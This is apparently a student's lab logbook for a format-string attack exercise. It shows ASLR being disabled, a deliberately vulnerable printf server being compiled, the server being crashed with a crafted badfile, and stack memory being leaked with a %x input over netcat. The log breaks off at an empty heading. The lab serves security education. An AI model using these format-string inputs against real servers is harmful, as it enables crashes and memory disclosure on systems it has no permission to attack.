# Loogbook 6 - Format String Attack Lab

## Setup Lab

### Turning off Countermeasure

```bash
[10/22/25]seed@VM:~/.../Format_String$ sudo sysctl -w kernel.randomize_va_space=0
kernel.randomize_va_space = 0
```

### The Vulnerable Program

```bash
[10/22/25]seed@VM:~/.../server-code$ make
gcc -o server server.c
gcc -DBUF_SIZE=100 -z execstack  -static -m32 -o format-32 format.c
format.c: In function ‘myprintf’:
format.c:44:5: warning: format not a string literal and no format arguments [-Wformat-security]
   44 |     printf(msg);
      |     ^~~~~~
gcc -DBUF_SIZE=100 -z execstack  -o format-64 format.c
format.c: In function ‘myprintf’:
format.c:44:5: warning: format not a string literal and no format arguments [-Wformat-security]
   44 |     printf(msg);
      |     ^~~~~~
[10/22/25]seed@VM:~/.../server-code$ make install
cp server ../fmt-containers
cp format-* ../fmt-containers
```

### Container Setup and Commands

```bash
[10/22/25]seed@VM:~/.../server-code$ dcup
Creating network "net-10.9.0.0" with the default driver
Creating server-10.9.0.5 ... done
Creating server-10.9.0.6 ... done
Attaching to server-10.9.0.5, server-10.9.0.6
```

```bash
[10/22/25]seed@VM:~/.../server-code$ dockps
d67babad8bf6  server-10.9.0.6
69d79817c1ee  server-10.9.0.5
[10/22/25]seed@VM:~/.../server-code$ docksh 69
root@69d79817c1ee:/fmt# whoami
root
```

## Task 1 - Crashing the Program

### Test

Client side:

```bash
[10/22/25]seed@VM:~/.../server-code$ echo hello | nc 10.9.0.5 9090
^C
```

Server side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffffd380
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 6 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffffd2a8
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 | hello
server-10.9.0.5 | The target variable's value (after):  0x11223344
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

### Bad File

Client side:

```bash
[10/22/25]seed@VM:~/.../attack-code$ python3 build_string.py
[10/22/25]seed@VM:~/.../attack-code$ ls
badfile  build_string.py  exploit.py
[10/22/25]seed@VM:~/.../attack-code$ cat badfile | nc 10.9.0.5 9090
```

Server side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffffd380
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 1500 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffffd2a8
server-10.9.0.5 | The target variable's value (before): 0x11223344
```

## Task 2 - Printing Out the Server Program's Memory

### Task 2.A - Stack Data

Client side:

```bash
[10/22/25]seed@VM:~/.../attack-code$ echo "input -> %x" | nc 10.9.0.5 9090
```

Server Side:

```bash
server-10.9.0.5 | Got a connection from 10.9.0.1
server-10.9.0.5 | Starting format
server-10.9.0.5 | The input buffer's address:    0xffffd480
server-10.9.0.5 | The secret message's address:  0x080b4008
server-10.9.0.5 | The target variable's address: 0x080e5068
server-10.9.0.5 | Waiting for user input ......
server-10.9.0.5 | Received 31 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffffd3a8
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 | input -> 11223344
server-10.9.0.5 | The target variable's value (after):  0x11223344
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

Only 1 `%x` is necessary to print 4 bytes.

### Task 2.B - Heap Data


